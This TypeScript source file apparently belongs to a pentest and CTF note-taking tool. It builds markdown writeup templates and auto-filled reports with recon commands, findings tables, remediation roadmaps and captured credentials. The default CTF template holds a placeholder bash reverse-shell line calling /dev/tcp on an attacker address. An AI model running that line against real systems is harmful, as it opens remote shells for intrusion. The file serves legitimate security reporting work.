import type { Machine } from '../types';
import type { Credential } from '../types/loot';
import type { LabFinding } from '../types/labStudy';
import { buildLabSummaryMarkdown } from './labMarkdownSummary';

export type WriteupTemplateId = 'executive' | 'ctf' | 'structured' | 'exam' | 'pentest';

export const WRITEUP_TEMPLATES: readonly { id: WriteupTemplateId; label: string; description: string }[] = [
  { id: 'executive', label: 'Executive Report', description: 'Exec summary, scored findings, PoC & phased remediation' },
  { id: 'structured', label: 'Structured Report (1.1 / 3.1)', description: 'Numbered 1.1–5.2 writeup, loot & CWE matrix' },
  { id: 'ctf', label: 'CTF Walkthrough', description: 'Numbered recon, foothold, privesc & flags' },
  { id: 'exam', label: 'OSCP / CPTS Exam', description: 'Numbered attack chain, proof & matrix' },
  { id: 'pentest', label: 'Client Pentest Report', description: 'Numbered scope, findings & remediation' },
];

export type FindingSeverityOption = 'Critical' | 'High' | 'Medium' | 'Low' | 'Info';

export interface StructuredFindingInput {
  title: string;
  severity: FindingSeverityOption;
  cvss?: string;
  cweCve?: string;
  affectedAsset?: string;
  impact?: string;
  pocCommand?: string;
  pocLang?: string;
  remediation?: string;
}

const SEVERITY_RANK: Record<string, number> = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };

const sortFindings = (findings: readonly LabFinding[]) =>
  [...findings].sort(
    (a, b) => (SEVERITY_RANK[a.severity] ?? 9) - (SEVERITY_RANK[b.severity] ?? 9) || (b.cvssScore ?? 0) - (a.cvssScore ?? 0),
  );

const cap = (s: string) => (s ? s[0].toUpperCase() + s.slice(1) : s);

const FINDING_BODY = (asset = '/endpoint') =>
  `- **Affected Asset:** \`${asset}\`\n- **Severity:** High | **CWE:** CWE-XXX\n- **Impact:** What an attacker can achieve.\n\n\`\`\`bash\n# Reproduction PoC\n\`\`\`\n\n> [!TIP] Remediation\n> Concrete fix and verification guidance.\n`;

export const FINDING_BLOCK_SNIPPET = `\n### [High] Vulnerability Title\n${FINDING_BODY()}`;

const FENCE_OPEN_RE = /^ {0,3}(`{3,}|~{3,})(.*)$/;

/** Tracks CommonMark fence transitions for one line. Returns the same object ref when unchanged. */
export function isFenceLineState(
  raw: string,
  state: { char: string; len: number },
): { char: string; len: number } {
  const m = FENCE_OPEN_RE.exec(raw);
  if (!state.char) {
    if (m) {
      const ch = m[1][0];
      if (ch === '~' || !m[2].includes('`')) {
        return { char: ch, len: m[1].length };
      }
    }
    return state;
  }
  if (m && m[1][0] === state.char && m[1].length >= state.len && m[2].trim() === '') {
    return { char: '', len: 0 };
  }
  return state;
}

/** Iterates lines outside CommonMark fenced code blocks (matching char, >= length, no backticks in backtick info). */
export function forEachNonFencedLine(text: string, visit: (line: string) => boolean | void): void {
  let state = { char: '', len: 0 };
  for (const raw of text.split(/\r?\n/)) {
    const next = isFenceLineState(raw, state);
    if (next !== state) {
      state = next;
      continue;
    }
    if (state.char) continue;
    if (visit(raw) === false) break;
  }
}

/** Reads active section/subsection numbers before the cursor, ignoring fenced code blocks. */
export function getSectionCounters(beforeCursor: string): { section: number; subsection: number } {
  let section = 0;
  let subsection = 0;
  forEachNonFencedLine(beforeCursor, (raw) => {
    const h2 = /^##\s+(?:(\d+)\.\s*)?/.exec(raw);
    if (h2) {
      section = h2[1] ? Number(h2[1]) : section + 1;
      subsection = 0;
      return;
    }
    const h3 = /^###\s+(\d+)\.(\d+)\b/.exec(raw);
    if (h3 && (section === 0 || Number(h3[1]) === section)) {
      section = Number(h3[1]);
      subsection = Math.max(subsection, Number(h3[2]));
    }
  });
  return { section, subsection };
}

/** Builds the next auto-numbered H2 (`## 4.`) or H3 (`### 3.3`) heading snippet for the cursor position. */
export function buildNumberedHeadingSnippet(beforeCursor: string, level: 2 | 3): string {
  const { section, subsection } = getSectionCounters(beforeCursor);
  return level === 2 ? `\n## ${section + 1}. Section Heading\n` : `\n### ${section || 1}.${subsection + 1} Subheading\n`;
}

/** Builds a numbered finding block (`### 3.3 Vulnerability Title`) matching the active section number. */
export function buildNumberedFindingSnippet(beforeCursor: string): string {
  const { section, subsection } = getSectionCounters(beforeCursor);
  return `\n### ${section || 1}.${subsection + 1} Vulnerability Title\n${FINDING_BODY()}`;
}

/** Builds a polished numbered finding block from structured composer inputs (never fabricates CVSS). */
export function buildStructuredFindingMarkdown(
  input: StructuredFindingInput,
  beforeCursor = '',
): string {
  const { section, subsection } = getSectionCounters(beforeCursor);
  const title = input.title.trim() || 'Vulnerability Title';
  const numPrefix = section > 0 ? `${section}.${subsection + 1} ` : '';
  const metaParts = [`**Severity:** ${input.severity}`];
  if (input.cvss?.trim()) metaParts.push(`**CVSS:** ${input.cvss.trim()}`);
  if (input.cweCve?.trim()) metaParts.push(`**CWE/CVE:** ${input.cweCve.trim()}`);
  const lines = [
    `\n### ${numPrefix}[${input.severity}] ${title}`,
    `- **Affected Asset:** \`${input.affectedAsset?.trim() || '/endpoint'}\``,
    `- ${metaParts.join(' | ')}`,
    `- **Impact:** ${input.impact?.trim() || 'Describe attacker impact and privilege gained.'}`,
  ];
  const lang = input.pocLang?.trim() || 'bash';
  const cmd = input.pocCommand?.trim() || '# Reproduction PoC';
  lines.push('', `\`\`\`${lang}`, cmd, '```');
  const fix = input.remediation?.trim() || 'Provide concrete remediation and verification steps.';
  lines.push('', '> [!TIP] Remediation', `> ${fix.replace(/\r?\n/g, '\n> ')}`, '');
  return lines.join('\n');
}

function formatPortsTable(m: Machine): string | null {
  const services = m.services ?? [];
  if (services.length > 0) {
    const rows = [...services]
      .sort((a, b) => a.port - b.port)
      .map((s) => `| ${s.port}/${s.protocol} | ${s.service || '-'} | ${s.version || '-'} | ${s.cveNotes?.replace(/\s*\n\s*/g, ' ') || s.state} |`);
    return `| Port | Service | Version | Notes |\n| :--- | :--- | :--- | :--- |\n${rows.join('\n')}`;
  }
  if (m.openPorts && m.openPorts.length > 0) {
    const rows = [...m.openPorts].sort((a, b) => a - b).map((p) => `| ${p}/tcp | - | - | Open |`);
    return `| Port | Service | Version | Notes |\n| :--- | :--- | :--- | :--- |\n${rows.join('\n')}`;
  }
  return null;
}

function formatExecutiveFindingsSection(m: Machine): string {
  const findings = m.isActive ? [] : sortFindings(m.findings ?? []);
  if (findings.length === 0) {
    return `| Finding | Severity | CWE/CVE | Affected Asset | Recommended Fix |\n| :--- | :--- | :--- | :--- | :--- |\n| [Primary Vulnerability] | High | CWE-XXX | \`${m.ip}\` | [Concrete fix] |\n\n### 2.1 [High] Primary Vulnerability Title\n${FINDING_BODY(`http://${m.ip}/endpoint`)}`;
  }
  const rows = findings.map((f) => {
    const sev = `${cap(f.severity)}${f.cvssScore !== undefined ? ` (${f.cvssScore.toFixed(1)})` : ''}`;
    return `| ${f.title} | ${sev} | ${f.cweCve || '-'} | \`${f.affectedService || m.ip}\` | ${f.remediation?.replace(/\s*\n\s*/g, ' ') || '-'} |`;
  });
  const cards = findings.map((f, idx) => {
    const sev = cap(f.severity);
    const meta = [`**Severity:** ${sev}`];
    if (f.cvssScore !== undefined) meta.push(`**CVSS:** ${f.cvssScore.toFixed(1)}`);
    if (f.cweCve) meta.push(`**CWE/CVE:** ${f.cweCve}`);
    const rem = f.remediation?.trim() || 'Apply vendor patch and verify fix.';
    return `### 2.${idx + 1} [${sev}] ${f.title}\n- **Affected Asset:** \`${f.affectedService || m.ip}\`\n- ${meta.join(' | ')}\n\n> [!TIP] Remediation\n> ${rem.replace(/\r?\n/g, '\n> ')}`;
  });
  return `| Finding | Severity | CWE/CVE | Affected Asset | Recommended Fix |\n| :--- | :--- | :--- | :--- | :--- |\n${rows.join('\n')}\n\n${cards.join('\n\n')}`;
}

function fm(m: Machine, fallbackTags: string): string {
  const today = new Date().toISOString().slice(0, 10);
  const tags = m.tags.length > 0 ? m.tags.join(', ') : fallbackTags;
  return `---\ntitle: "${m.platform || 'CTF'} Writeup - ${m.name}"\ntarget_ip: "${m.ip}"\nplatform: "${m.platform}"\nos: "${m.os}"\ndifficulty: "${m.difficulty}"\nstatus: "${m.status}"\nuser_flag: "${m.userFlag || 'FLAG{...}'}"\nroot_flag: "${m.rootFlag || 'FLAG{...}'}"\ntime_spent: "${Math.round(m.timeSpentSeconds / 60)} minutes"\ntags: [${tags}]\ndate: "${today}"\nauthor: "ZeroBox Operator"\n---`;
}

export function generateWriteupTemplate(m: Machine, templateId: WriteupTemplateId = 'ctf'): string {
  const meta = `**Target IP:** \`${m.ip}\` | **OS:** ${m.os} | **Platform:** ${m.platform} | **Difficulty:** ${m.difficulty}`;
  const nmap = `\`\`\`bash\nnmap -sC -sV -Pn --min-rate 2000 -oN nmap_quick.txt ${m.ip}\n\`\`\`\n\n| Port | Service | Version | Notes / Attack Surface |\n| :--- | :--- | :--- | :--- |\n| 22/tcp | ssh | OpenSSH | Check banner & key auth |\n| 80/tcp | http | Apache | Enumerate vhosts & endpoints |`;
  const ffuf = `\`\`\`bash\nffuf -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -u http://${m.ip}/FUZZ -ac\n\`\`\`\n\n| Status | Discovered Paths | Observations |\n| :--- | :--- | :--- |\n| 200 | \`/index.php\` | Entry point |\n| 302 | \`/dashboard.php\` | Auth redirect |`;
  const uFlag = m.userFlag || 'FLAG{...}';
  const rFlag = m.rootFlag || 'FLAG{...}';
  const recon = `## 2. Reconnaissance & Enumeration\n### 2.1 TCP Port & Service Scan\n${nmap}\n\n### 2.2 Web Directory & File Enumeration\n${ffuf}`;
  const matrix = `| Finding | Severity | CWE | Affected Asset | Recommended Fix |\n| :--- | :--- | :--- | :--- | :--- |\n| [Primary Vulnerability] | Critical | CWE-XXX | \`${m.ip}\` | [Concrete fix] |`;
  const summary = `## 5. Post-Exploitation Loot & Findings Summary\n### 5.1 Captured Loot\n| Item | Value | Source |\n| :--- | :--- | :--- |\n| Credentials | \`user:pass\` | Enumeration |\n| User Flag | \`${uFlag}\` | Foothold |\n| Root / Admin Flag | \`${rFlag}\` | Escalation |\n\n### 5.2 Findings & Remediation Matrix\n${matrix}\n`;

  if (templateId === 'executive') {
    const findings = m.isActive ? [] : sortFindings(m.findings ?? []);
    const execLead =
      findings.length > 0
        ? `During the authorized engagement against **${m.name}** (\`${m.ip}\`, ${m.os}), ${findings.length} security finding${findings.length === 1 ? ' was' : 's were'} documented (highest severity: **${cap(findings[0].severity)}**).`
        : `Assessment record for **${m.name}** (\`${m.ip}\`, ${m.os}). Summarize engagement scope, initial foothold, and highest-risk business impact below.`;
    const portsBlock = formatPortsTable(m) ?? nmap;
    return `${fm(m, 'executive, pentest, report')}\n\n# ${m.name} — Executive Penetration Testing Report\n${meta}\n\n---\n\n## 1. Executive Summary\n${execLead}\n\n- **Attack Chain:** \`Enumeration\` → \`Initial Foothold\` → \`Privilege Escalation\`\n- **Overall Risk:** ${findings.length > 0 ? cap(findings[0].severity) : 'Unscored'}\n\n---\n\n## 2. Vulnerability & Risk Breakdown\n${formatExecutiveFindingsSection(m)}\n\n---\n\n## 3. Technical Attack Log & Evidence (PoC)\n### 3.1 Exposed Services & Attack Surface\n${portsBlock}\n\n### 3.2 Exploitation & Privilege Escalation Proof\n\`\`\`bash\n# Reproduction command & proof output\n\`\`\`\n\n---\n\n## 4. Remediation & Hardening Roadmap\n- **Phase 1 (< 24 hours):** Patch exposed internet-facing services, rotate compromised credentials, and disable anonymous/default logins.\n- **Phase 2 (< 7 days):** Enforce least privilege, strip unnecessary SUID/sudo permissions, and segment network tiers.\n- **Phase 3 (< 30 days):** Deploy centralized audit logging, EDR/SIEM alerting, and recurring vulnerability assessments.\n\n---\n\n## 5. Captured Loot & Flags\n| Item | Value | Source |\n| :--- | :--- | :--- |\n| User Flag | \`${uFlag}\` | Foothold |\n| Root / Admin Flag | \`${rFlag}\` | Escalation |\n`;
  }

  if (templateId === 'structured') {
    return `${fm(m, 'ctf, web, pentest')}\n\n# ${m.name} — Penetration Testing Report & Writeup\n${meta}\n\n---\n\n## 1. Executive Summary & Scope\n### 1.1 Scope & Methodology\n- **Authorization:** Isolated ${m.platform} lab assessment (\`${m.ip}\`).\n- **Methodology:** \`nmap\` discovery, \`ffuf\` enumeration, web/API analysis, and post-exploitation.\n\n### 1.2 Attack Chain Overview\n- **Attack Chain:** \`Enumeration\` → \`Vuln 1\` → \`Foothold\` → \`Privilege Escalation\`\n- **Initial Foothold:** [Summarize foothold]\n- **Escalation & Impact:** [Summarize escalation & flags]\n\n---\n\n${recon}\n\n---\n\n## 3. Vulnerability Analysis & Foothold Exploitation\n### 3.1 [Primary Vulnerability Title]\n- **Affected Asset:** \`http://${m.ip}/endpoint\`\n\n[Discovery, root cause & screenshots]\n\n\`\`\`bash\n# Exploit / PoC\n\`\`\`\n\n### 3.2 [Chained Vulnerability / Bypass]\n- **Affected Asset:** \`/endpoint\`\n\n[Chained step details]\n\n---\n\n## 4. Privilege Escalation & Proof of Concept\n### 4.1 Internal Enumeration & Escalation\n- **Affected Asset:** \`/path-or-service\`\n\n\`\`\`bash\n# Escalation PoC\n\`\`\`\n\n### 4.2 Root / Admin Access & Flags\n- **User Flag:** \`${uFlag}\`\n- **Root / Admin Flag:** \`${rFlag}\`\n\n---\n\n${summary}`;
  }

  if (templateId === 'exam') {
    return `${fm(m, 'exam, oscp, cpts')}\n\n# ${m.name} — Exam Penetration Testing Report\n${meta}\n\n---\n\n## 1. Executive Summary & Attack Chain\n### 1.1 Attack Chain Overview\n- **Attack Chain:** \`Enumeration\` → \`Foothold\` → \`Privilege Escalation\`\n- **Foothold:** [Summary]\n- **Privilege Escalation:** [Summary]\n\n> [!IMPORTANT] Proof Flags\n> User: \`${m.userFlag || 'local.txt'}\` · Root: \`${m.rootFlag || 'proof.txt'}\`\n\n---\n\n${recon}\n\n---\n\n## 3. Initial Foothold\n### 3.1 [Vulnerability & Exploitation PoC]\n- **Affected Asset:** \`http://${m.ip}/endpoint\`\n\n\`\`\`bash\n# Exploit command\n\`\`\`\n\n---\n\n## 4. Privilege Escalation\n### 4.1 Local Enumeration & Escalation\n- [ ] Check \`sudo -l\` / SUID / credentials / services\n\n\`\`\`bash\n# Escalation command & proof\n\`\`\`\n\n---\n\n${summary}`;
  }

  if (templateId === 'pentest') {
    return `${fm(m, 'pentest, report')}\n\n# ${m.name} — Penetration Testing Report\n${meta}\n\n---\n\n## 1. Scope & Executive Summary\n### 1.1 Scope & Authorization\n- **Scope:** \`${m.ip}\` (${m.name}, ${m.os})\n- **Overall Risk:** [Summarize business impact]\n\n---\n\n## 2. Findings Summary Matrix\n${matrix}\n\n---\n\n## 3. Technical Finding Details\n### 3.1 [High] Primary Vulnerability Title\n${FINDING_BODY()}\n---\n\n## 4. Attack Surface & Reconnaissance\n### 4.1 TCP Port & Service Scan\n${nmap}\n\n---\n\n## 5. Hardening Roadmap\n### 5.1 Remediation Priorities\n- **Immediate (< 24h):** Patch critical flaws & rotate secrets.\n- **Short-Term (< 7d):** Enforce MFA, least privilege & validation.\n- **Long-Term (< 30d):** Audit logging & recurring reviews.\n`;
  }

  return `${fm(m, 'ctf, pentest, writeup')}\n\n# ${m.name} - Writeup & Penetration Testing Report\n${meta}\n\n---\n\n## 1. Executive Summary & Difficulty Breakdown\n### 1.1 Scope & Attack Chain\n- **Initial Foothold Vector:** [SQLi / LFI / IDOR / RCE]\n- **Privilege Escalation Vector:** [SUID / Sudo / Kernel / ADCS]\n- **Perceived Rating:** ${m.difficulty} (Official) vs ${m.perceivedDifficulty || m.difficulty} (Perceived)\n\n---\n\n${recon}\n\n---\n\n## 3. Vulnerability Analysis & Foothold Exploitation\n### 3.1 Discovery & Vulnerability Analysis\n- **Affected Asset:** \`http://${m.ip}/endpoint\`\n\n[Detail attack vector]\n\n### 3.2 Exploitation PoC & User Flag\n\`\`\`bash\nbash -i >& /dev/tcp/10.10.14.X/4444 0>&1\n\`\`\`\n\n- **User Flag:** \`${uFlag}\`\n\n---\n\n## 4. Privilege Escalation & Proof of Concept\n### 4.1 Internal Enumeration\n- [ ] Run LinPEAS / WinPEAS & check \`sudo -l\`\n\`\`\`bash\nsudo -l\n\`\`\`\n\n### 4.2 Root Escalation & System Flag\n- **Root Flag:** \`${rFlag}\`\n\n---\n\n${summary}`;
}

export interface AutoFillReportResult {
  markdown: string;
  stats: { ports: number; findings: number; creds: number; hasNotes: boolean };
}

/**
 * Assembles an Executive-grade target report draft from real recorded ZeroBox intelligence
 * (ports/services, triage, scored findings, timeline via `buildLabSummaryMarkdown`, target-scoped vault loot,
 * and bound field log / quick notes). Returns empty markdown for active HTB targets or when no real data exists.
 */
export function buildAutoFilledTargetReport(params: {
  machine: Machine;
  credentials: readonly Credential[];
  fieldLogTitle?: string;
  fieldLogMarkdown?: string;
}): AutoFillReportResult {
  const { machine, credentials, fieldLogTitle, fieldLogMarkdown } = params;
  if (machine.isActive) {
    return { markdown: '', stats: { ports: 0, findings: 0, creds: 0, hasNotes: false } };
  }

  const targetCreds = credentials.filter((c) => c.sourceMachineId === machine.id);
  const portsCount = (machine.services?.length ?? 0) || (machine.openPorts?.length ?? 0);
  const findingsCount = machine.findings?.length ?? 0;
  const trimmedFieldLog = fieldLogMarkdown?.trim() || '';
  const trimmedQuick = machine.quickNotes?.trim() || '';
  const hasNotes = Boolean(trimmedFieldLog || trimmedQuick);
  const labSummary = buildLabSummaryMarkdown(machine, { headingLevel: 3 });

  if (!labSummary && targetCreds.length === 0 && !hasNotes) {
    return { markdown: '', stats: { ports: 0, findings: 0, creds: 0, hasNotes: false } };
  }

  let report = generateWriteupTemplate(machine, 'executive');
  const extras: string[] = [];

  if (labSummary) {
    extras.push(`## 6. Synced Lab Study Summary\n${labSummary}`);
  }
  if (targetCreds.length > 0) {
    const cleanCell = (v: string) => v.replace(/\s*\r?\n\s*/g, ' ').replace(/\|/g, '\\|');
    const credRows = targetCreds.map(
      (c) => `| \`${cleanCell(c.username)}\` | \`${cleanCell(c.secret)}\` | ${cleanCell(c.type)} | ${cleanCell(c.notes || machine.name)} |`,
    );
    const credBlock = `\n### 5.1 Vault Credentials\n| Username | Secret / Hash | Type | Notes |\n| :--- | :--- | :--- | :--- |\n${credRows.join('\n')}\n`;
    report = report.replace(/(\| Root \/ Admin Flag \|[^\n]*\n)/, (_match, p1: string) => `${p1}${credBlock}`);
  }
  if (trimmedFieldLog) {
    extras.push(`## ${extras.length + 6}. Imported Field Log${fieldLogTitle ? ` (${fieldLogTitle})` : ''}\n${trimmedFieldLog}`);
  }
  if (trimmedQuick) {
    extras.push(`## ${extras.length + 6}. Quick Notes\n${trimmedQuick}`);
  }

  const markdown = extras.length > 0 ? `${report.trimEnd()}\n\n---\n\n${extras.join('\n\n---\n\n')}\n` : report;
  return {
    markdown,
    stats: { ports: portsCount, findings: findingsCount, creds: targetCreds.length, hasNotes },
  };
}

